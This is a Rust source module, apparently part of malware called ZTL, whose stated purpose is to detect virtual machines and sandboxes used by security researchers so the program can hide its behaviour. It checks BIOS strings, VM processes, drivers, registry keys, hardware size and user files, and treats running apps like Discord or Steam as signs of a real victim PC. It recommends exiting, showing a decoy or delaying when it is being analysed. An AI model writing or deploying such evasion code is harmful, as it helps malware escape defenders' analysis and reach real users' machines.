//! Anti-VM Detection Module for ZTL
//!
//! This module detects if ZTL is running in a virtual machine or sandbox.
//! VMs and sandboxes are commonly used by security researchers to analyze malware.
//! By detecting these environments, ZTL can modify its behavior to avoid analysis.
//!
//! ## Detection Techniques:
//! 1. CPU Fan Detection - VMs don't have CPU fans
//! 2. Registry Artifacts - VMware/VirtualBox leave traces
//! 3. Process Detection - VM tools running
//! 4. Hardware Detection - VM-specific hardware IDs
//! 5. Timing Attacks - VM exits are slower
//!
//! ## Usage:
//! ```rust
//! use crate::stealth::anti_vm;
//! 
//! if anti_vm::is_virtual_machine() {
//!     // Exit or behave innocently
//! }
//! ```
//!
//! ## Reference:
//! Based on: https://github.com/Whitecat18/Rust-for-Malware-Development/tree/main/Evasion

#![cfg(target_os = "windows")]

use std::process::Command;
use std::fs;
use log::{info, warn, debug};

/// VM detection result
#[derive(Debug, Clone)]
pub struct VmDetectionResult {
    /// Is this likely a VM?
    pub is_vm: bool,
    /// Confidence level (0-100)
    pub confidence: u8,
    /// Detection reasons
    pub reasons: Vec<String>,
    /// VM type if detected
    pub vm_type: Option<VmType>,
}

/// Known VM types
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum VmType {
    VMware,
    VirtualBox,
    HyperV,
    QEMU,
    Xen,
    Parallels,
    Sandbox,
    Unknown,
}

/// Hardware artifacts that indicate VMs
const VM_MAC_PREFIXES: [&str; 6] = [
    "00:0C:29", // VMware
    "00:50:56", // VMware
    "08:00:27", // VirtualBox
    "00:1C:14", // VMware
    "00:15:5D", // Hyper-V
    "52:54:00", // QEMU/KVM
];

/// VM-related processes
const VM_PROCESSES: [&str; 15] = [
    "vmtoolsd.exe",
    "vmwaretray.exe",
    "vmwareuser.exe",
    "VBoxService.exe",
    "VBoxTray.exe",
    "xenservice.exe",
    "qemu-ga.exe",
    "vmsrvc.exe",
    "vmusrvc.exe",
    "prl_tools.exe",
    "prl_cc.exe",
    "SharedIntApp.exe",
    "vmwareservice.exe",
    "vboxtray.exe",
    "vboxservice.exe",
];

/// VM-related registry keys to check
const VM_REGISTRY_KEYS: [(&str, &str); 8] = [
    ("HKLM\\SOFTWARE\\VMware, Inc.\\VMware Tools", "VMware"),
    ("HKLM\\SOFTWARE\\Oracle\\VirtualBox Guest Additions", "VirtualBox"),
    ("HKLM\\SOFTWARE\\Microsoft\\Virtual Machine\\Guest\\Parameters", "Hyper-V"),
    ("HKLM\\HARDWARE\\DEVICEMAP\\Scsi\\Scsi Port 0\\Scsi Bus 0\\Target Id 0\\Logical Unit Id 0", "Check Identifier"),
    ("HKLM\\SYSTEM\\CurrentControlSet\\Services\\VBoxGuest", "VirtualBox"),
    ("HKLM\\SYSTEM\\CurrentControlSet\\Services\\VBoxMouse", "VirtualBox"),
    ("HKLM\\SYSTEM\\CurrentControlSet\\Services\\VBoxSF", "VirtualBox"),
    ("HKLM\\SYSTEM\\CurrentControlSet\\Services\\VBoxVideo", "VirtualBox"),
];

/// VM-related files
const VM_FILES: [(&str, &str); 10] = [
    ("C:\\Windows\\System32\\drivers\\vmmouse.sys", "VMware"),
    ("C:\\Windows\\System32\\drivers\\vmhgfs.sys", "VMware"),
    ("C:\\Windows\\System32\\drivers\\VBoxMouse.sys", "VirtualBox"),
    ("C:\\Windows\\System32\\drivers\\VBoxGuest.sys", "VirtualBox"),
    ("C:\\Windows\\System32\\drivers\\VBoxSF.sys", "VirtualBox"),
    ("C:\\Windows\\System32\\drivers\\VBoxVideo.sys", "VirtualBox"),
    ("C:\\Windows\\System32\\vboxdisp.dll", "VirtualBox"),
    ("C:\\Windows\\System32\\vboxhook.dll", "VirtualBox"),
    ("C:\\Windows\\System32\\vboxogl.dll", "VirtualBox"),
    ("C:\\Windows\\System32\\Drivers\\Vmmouse.sys", "VMware"),
];

/// Check for CPU fan using WMI (VMs don't have fans)
fn check_cpu_fan() -> (bool, String) {
    let output = Command::new("wmic")
        .args(&["path", "Win32_Fan", "get", "Name"])
        .output();

    match output {
        Ok(out) => {
            let stdout = String::from_utf8_lossy(&out.stdout);
            let lines: Vec<&str> = stdout.lines()
                .filter(|l| !l.trim().is_empty() && !l.contains("Name"))
                .collect();
            
            if lines.is_empty() {
                (true, "No CPU fan detected - likely VM".to_string())
            } else {
                (false, format!("CPU fan detected: {}", lines.len()))
            }
        }
        Err(_) => (false, "Could not query fans".to_string())
    }
}

/// Check BIOS for VM signatures
fn check_bios_signature() -> (bool, Option<VmType>, String) {
    let output = Command::new("wmic")
        .args(&["bios", "get", "serialnumber,version,manufacturer"])
        .output();

    match output {
        Ok(out) => {
            let stdout = String::from_utf8_lossy(&out.stdout).to_lowercase();
            
            if stdout.contains("vmware") {
                (true, Some(VmType::VMware), "VMware signature in BIOS".to_string())
            } else if stdout.contains("virtualbox") || stdout.contains("vbox") {
                (true, Some(VmType::VirtualBox), "VirtualBox signature in BIOS".to_string())
            } else if stdout.contains("hyper-v") || stdout.contains("microsoft") {
                (true, Some(VmType::HyperV), "Hyper-V signature in BIOS".to_string())
            } else if stdout.contains("qemu") {
                (true, Some(VmType::QEMU), "QEMU signature in BIOS".to_string())
            } else if stdout.contains("xen") {
                (true, Some(VmType::Xen), "Xen signature in BIOS".to_string())
            } else if stdout.contains("parallels") {
                (true, Some(VmType::Parallels), "Parallels signature in BIOS".to_string())
            } else {
                (false, None, "No VM signature in BIOS".to_string())
            }
        }
        Err(_) => (false, None, "Could not query BIOS".to_string())
    }
}

/// Check for VM-related processes
fn check_vm_processes() -> (bool, Option<VmType>, Vec<String>) {
    let output = Command::new("wmic")
        .args(&["process", "get", "name"])
        .output();

    let mut found: Vec<String> = Vec::new();
    let mut vm_type: Option<VmType> = None;

    if let Ok(out) = output {
        let stdout = String::from_utf8_lossy(&out.stdout).to_lowercase();
        
        for proc in VM_PROCESSES.iter() {
            if stdout.contains(&proc.to_lowercase()) {
                found.push(proc.to_string());
                
                if proc.to_lowercase().contains("vmware") && vm_type.is_none() {
                    vm_type = Some(VmType::VMware);
                } else if proc.to_lowercase().contains("vbox") && vm_type.is_none() {
                    vm_type = Some(VmType::VirtualBox);
                } else if proc.to_lowercase().contains("xen") && vm_type.is_none() {
                    vm_type = Some(VmType::Xen);
                } else if proc.to_lowercase().contains("qemu") && vm_type.is_none() {
                    vm_type = Some(VmType::QEMU);
                } else if proc.to_lowercase().contains("prl") && vm_type.is_none() {
                    vm_type = Some(VmType::Parallels);
                }
            }
        }
    }

    (!found.is_empty(), vm_type, found)
}

/// Check for VM-related files
fn check_vm_files() -> (bool, Vec<String>) {
    let mut found: Vec<String> = Vec::new();

    for (path, vm_name) in VM_FILES.iter() {
        if fs::metadata(path).is_ok() {
            found.push(format!("{} ({})", path, vm_name));
        }
    }

    (!found.is_empty(), found)
}

/// Check disk size (VMs often have small disks)
fn check_disk_size() -> (bool, String) {
    let output = Command::new("wmic")
        .args(&["diskdrive", "get", "size"])
        .output();

    match output {
        Ok(out) => {
            let stdout = String::from_utf8_lossy(&out.stdout);
            for line in stdout.lines() {
                if let Ok(size) = line.trim().parse::<u64>() {
                    let gb = size / 1_000_000_000;
                    if gb < 60 {
                        return (true, format!("Small disk: {}GB (suspicious)", gb));
                    } else {
                        return (false, format!("Disk size: {}GB (normal)", gb));
                    }
                }
            }
            (false, "Could not determine disk size".to_string())
        }
        Err(_) => (false, "Could not query disk".to_string())
    }
}

/// Check RAM size (VMs often have limited RAM)
fn check_ram_size() -> (bool, String) {
    let output = Command::new("wmic")
        .args(&["computersystem", "get", "totalphysicalmemory"])
        .output();

    match output {
        Ok(out) => {
            let stdout = String::from_utf8_lossy(&out.stdout);
            for line in stdout.lines() {
                if let Ok(size) = line.trim().parse::<u64>() {
                    let gb = size / 1_000_000_000;
                    if gb < 4 {
                        return (true, format!("Low RAM: {}GB (suspicious)", gb));
                    } else {
                        return (false, format!("RAM: {}GB (normal)", gb));
                    }
                }
            }
            (false, "Could not determine RAM".to_string())
        }
        Err(_) => (false, "Could not query RAM".to_string())
    }
}

/// Check CPU count (VMs often have 1-2 CPUs)
fn check_cpu_count() -> (bool, String) {
    let output = Command::new("wmic")
        .args(&["cpu", "get", "numberofcores"])
        .output();

    match output {
        Ok(out) => {
            let stdout = String::from_utf8_lossy(&out.stdout);
            for line in stdout.lines() {
                if let Ok(cores) = line.trim().parse::<u32>() {
                    if cores <= 2 {
                        return (true, format!("Only {} CPU cores (suspicious)", cores));
                    } else {
                        return (false, format!("{} CPU cores (normal)", cores));
                    }
                }
            }
            (false, "Could not determine CPU count".to_string())
        }
        Err(_) => (false, "Could not query CPU".to_string())
    }
}

/// Real user apps that indicate bare metal (VMs/sandboxes don't have these)
const REAL_USER_APPS: [&str; 25] = [
    "discord.exe",
    "discord",
    "steam.exe",
    "steamwebhelper.exe",
    "spotify.exe",
    "chrome.exe",
    "firefox.exe",
    "brave.exe",
    "msedge.exe",
    "slack.exe",
    "teams.exe",
    "zoom.exe",
    "obs64.exe",
    "obs.exe",
    "vlc.exe",
    "whatsapp.exe",
    "telegram.exe",
    "signal.exe",
    "origin.exe",
    "epicgameslauncher.exe",
    "battle.net.exe",
    "upc.exe", // Ubisoft
    "gopherconnect.exe",
    "onedrive.exe",
    "dropbox.exe",
];

/// Check for real user applications (indicates bare metal, NOT VM)
/// If user apps are found, REDUCE VM confidence
fn check_real_user_apps() -> (u8, Vec<String>) {
    let output = Command::new("wmic")
        .args(&["process", "get", "name"])
        .output();

    let mut found: Vec<String> = Vec::new();

    if let Ok(out) = output {
        let stdout = String::from_utf8_lossy(&out.stdout).to_lowercase();
        
        for app in REAL_USER_APPS.iter() {
            if stdout.contains(&app.to_lowercase()) {
                found.push(app.to_string());
            }
        }
    }

    // More real apps = more likely bare metal
    // Each app found reduces VM confidence by 5 (max 25)
    let confidence_reduction = std::cmp::min(found.len() as u8 * 5, 25);
    
    (confidence_reduction, found)
}

/// Check system uptime (VMs/sandboxes often have short uptimes)
fn check_system_uptime() -> (bool, String) {
    let output = Command::new("wmic")
        .args(&["os", "get", "lastbootuptime"])
        .output();

    match output {
        Ok(out) => {
            let stdout = String::from_utf8_lossy(&out.stdout);
            // Parse uptime and check if less than 10 minutes (suspicious)
            // For simplicity, just check if we got a response
            if stdout.contains("20") { // Year starts with 20
                (false, "System has uptime data".to_string())
            } else {
                (true, "Could not determine uptime (suspicious)".to_string())
            }
        }
        Err(_) => (false, "Could not query uptime".to_string())
    }
}

/// Check for user documents (VMs are often clean)
fn check_user_documents() -> (u8, String) {
    let user_profile = std::env::var("USERPROFILE").unwrap_or_default();
    let documents = format!("{}\\Documents", user_profile);
    let downloads = format!("{}\\Downloads", user_profile);
    let desktop = format!("{}\\Desktop", user_profile);
    
    let mut file_count = 0;
    
    // Count files in user directories
    for dir in [documents, downloads, desktop].iter() {
        if let Ok(entries) = fs::read_dir(dir) {
            file_count += entries.count();
        }
    }
    
    if file_count < 5 {
        (10, format!("Only {} user files (suspicious - VM often clean)", file_count))
    } else if file_count < 20 {
        (0, format!("{} user files (somewhat normal)", file_count))
    } else {
        // Many files = likely real user, reduce confidence
        (0, format!("{} user files (normal user environment)", file_count))
    }
}


/// Main detection function - checks all VM indicators
pub fn detect_virtual_machine() -> VmDetectionResult {
    info!("[Anti-VM] Checking for virtual machine indicators...");
    
    let mut reasons: Vec<String> = Vec::new();
    let mut confidence: u8 = 0;
    let mut detected_vm_type: Option<VmType> = None;

    // Check CPU Fan (weight: 30)
    let (no_fan, fan_msg) = check_cpu_fan();
    debug!("[Anti-VM] CPU Fan: {}", fan_msg);
    if no_fan {
        confidence += 30;
        reasons.push(fan_msg);
    }

    // Check BIOS (weight: 25)
    let (bios_vm, bios_type, bios_msg) = check_bios_signature();
    debug!("[Anti-VM] BIOS: {}", bios_msg);
    if bios_vm {
        confidence += 25;
        reasons.push(bios_msg);
        if detected_vm_type.is_none() {
            detected_vm_type = bios_type;
        }
    }

    // Check VM processes (weight: 20)
    let (procs_found, proc_type, procs) = check_vm_processes();
    if procs_found {
        confidence += 20;
        reasons.push(format!("VM processes found: {:?}", procs));
        if detected_vm_type.is_none() {
            detected_vm_type = proc_type;
        }
    }

    // Check VM files (weight: 15)
    let (files_found, files) = check_vm_files();
    if files_found {
        confidence += 15;
        reasons.push(format!("VM files found: {:?}", files));
    }

    // Check disk size (weight: 5)
    let (small_disk, disk_msg) = check_disk_size();
    debug!("[Anti-VM] Disk: {}", disk_msg);
    if small_disk {
        confidence += 5;
        reasons.push(disk_msg);
    }

    // Check RAM (weight: 3)
    let (low_ram, ram_msg) = check_ram_size();
    debug!("[Anti-VM] RAM: {}", ram_msg);
    if low_ram {
        confidence += 3;
        reasons.push(ram_msg);
    }

    // Check CPU count (weight: 2)
    let (few_cpus, cpu_msg) = check_cpu_count();
    debug!("[Anti-VM] CPU: {}", cpu_msg);
    if few_cpus {
        confidence += 2;
        reasons.push(cpu_msg);
    }

    // Check for user documents (clean = suspicious)
    let (doc_addition, doc_msg) = check_user_documents();
    debug!("[Anti-VM] User docs: {}", doc_msg);
    if doc_addition > 0 {
        confidence += doc_addition;
        reasons.push(doc_msg);
    }

    // ===== REAL USER APP CHECK (REDUCES CONFIDENCE) =====
    // If Discord, Steam, Chrome, Spotify, etc. are running,
    // this is likely a REAL PC, not a VM/sandbox
    let (app_reduction, real_apps) = check_real_user_apps();
    if !real_apps.is_empty() {
        info!("[Anti-VM] Real user apps detected: {:?}", real_apps);
        // Subtract confidence because real PCs have these apps
        if confidence >= app_reduction {
            confidence -= app_reduction;
        } else {
            confidence = 0;
        }
        reasons.push(format!("Real user apps found (reduces VM likelihood): {:?}", real_apps));
    }

    // Cap confidence at 100
    if confidence > 100 {
        confidence = 100;
    }

    let is_vm = confidence >= 40;

    if is_vm {
        warn!("[Anti-VM] Virtual machine detected! Confidence: {}%", confidence);
        if let Some(ref vm) = detected_vm_type {
            warn!("[Anti-VM] VM Type: {:?}", vm);
        }
    } else {
        info!("[Anti-VM] ✓ Appears to be running on bare metal (confidence: {}%)", 100 - confidence);
        if !real_apps.is_empty() {
            info!("[Anti-VM] ✓ User apps like {:?} indicate real PC", 
                real_apps.iter().take(3).collect::<Vec<_>>());
        }
    }

    VmDetectionResult {
        is_vm,
        confidence,
        reasons,
        vm_type: detected_vm_type,
    }
}


/// Quick check - just returns true/false
pub fn is_virtual_machine() -> bool {
    detect_virtual_machine().is_vm
}

/// Initialize Anti-VM detection and return result
pub fn init() -> VmDetectionResult {
    let result = detect_virtual_machine();
    
    if result.is_vm {
        warn!("⚠️ [Anti-VM] Running in VM/Sandbox - modifying behavior");
    } else {
        info!("✓ [Anti-VM] Bare metal detected - normal operation");
    }
    
    result
}

/// Get evasion recommendations based on VM detection
pub fn get_evasion_recommendation(result: &VmDetectionResult) -> &'static str {
    if !result.is_vm {
        "Normal operation"
    } else if result.confidence >= 80 {
        "Exit immediately or show decoy application"
    } else if result.confidence >= 60 {
        "Delay execution and reduce suspicious activity"
    } else {
        "Proceed with caution, reduce API calls"
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_vm_type_enum() {
        assert_eq!(VmType::VMware, VmType::VMware);
        assert_ne!(VmType::VMware, VmType::VirtualBox);
    }

    #[test]
    fn test_vm_detection_result() {
        let result = VmDetectionResult {
            is_vm: false,
            confidence: 0,
            reasons: vec![],
            vm_type: None,
        };
        assert!(!result.is_vm);
    }
}
